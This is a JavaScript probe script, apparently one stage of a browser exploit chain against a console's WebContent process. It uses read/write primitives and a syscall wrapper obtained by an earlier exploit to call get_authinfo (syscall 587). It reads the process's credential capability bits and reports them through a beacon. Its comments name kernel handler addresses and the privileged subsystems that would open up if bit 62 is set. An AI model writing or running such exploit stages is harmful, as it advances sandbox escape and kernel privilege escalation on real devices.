// probe560 — direct cred+0x60 bit-62 classification via get_authinfo(587).
//
// The capability census (research/subagent_capability_census.md) is a clean
// negative conditional on cred+0x60 bit62 == 0. The one value it could not
// settle statically is that bit. get_authinfo returns an 0x88-byte record:
//   +0x00 authid (u64)
//   +0x08 caps top three bits: 0x7000000000000000 & cred[0x60]
// The handler (0xffffffff806ea4e0) zeroes the local record, checks
// cap_check(td, 0x2ae); unprivileged callers take the authid-range path
// (0x806ea590) which still copies the top-three caps bits at +0x08. So this is
// a valid bit62 oracle for WebContent even without cap 0x2ae.
//
// Safe: one syscall, read-only. If cap62=0 the cap-gated census is definitively
// closed; if cap62=1, budget/APR/dmem/uvd/regmgr/mdbg/a53mmsys open.
const P560_GET_AUTHINFO = 587;

let p560_buf = 0;

function poc_prepare() {
  p560_buf = malloc(0x100);
  for (let i = 0; i < 0x100; i++) write8(p560_buf + i, 0);
  globalThis.POC_ROUNDS = 1;
  globalThis.PROBE_OUTPUTS = [{ addr: p560_buf, length: 0x88, tag: 'authinfo' }];
  globalThis.POC_OUTPUT_EACH_ROUND = true;
}

function poc_run() {
  const t = native_context.targets;
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  return [
    { rax: P560_GET_AUTHINFO, address: t.syscall_wrapper, args: [0, p560_buf], tag: 'get_authinfo' },
    ER,
  ];
}

function p560_num(x) {
  if (x === null || x === undefined) return -2;
  if (typeof x === 'number') return x;
  return Number(BigInt.asIntN(64, x));
}
function p560_errno(x) {
  try {
    const p = BigInt.asUintN(64, x);
    if (p < 0x800000000n || p >= 0x900000000n) return -1;
    return read_uint32(read_memory(Number(p), 4, 'p560e'), 0);
  } catch (e) {
    return -1;
  }
}
function p560_u64(off) {
  const lo = BigInt(read_uint32(read_memory(p560_buf + off, 4, 'p560l'), 0));
  const hi = BigInt(read_uint32(read_memory(p560_buf + off + 4, 4, 'p560h'), 0));
  return (hi << 32n) | lo;
}

function poc_done() {
  const v = globalThis.POC_PREV;
  let authid = 0n, caps = 0n;
  try {
    authid = p560_u64(0);
    caps = p560_u64(8);
  } catch (e) {}
  const cap62 = (caps >> 62n) & 1n;
  const cap61 = (caps >> 61n) & 1n;
  const cap60 = (caps >> 60n) & 1n;
  beacon(
    'P560',
    `ret=${p560_num(v[1])}|errno=${p560_errno(v[2])}|authid=0x${authid.toString(16)}` +
      `|caps=0x${caps.toString(16)}|cap60=${cap60}|cap61=${cap61}|cap62=${cap62}`,
  );
  return false;
}

function poc_finish() {}
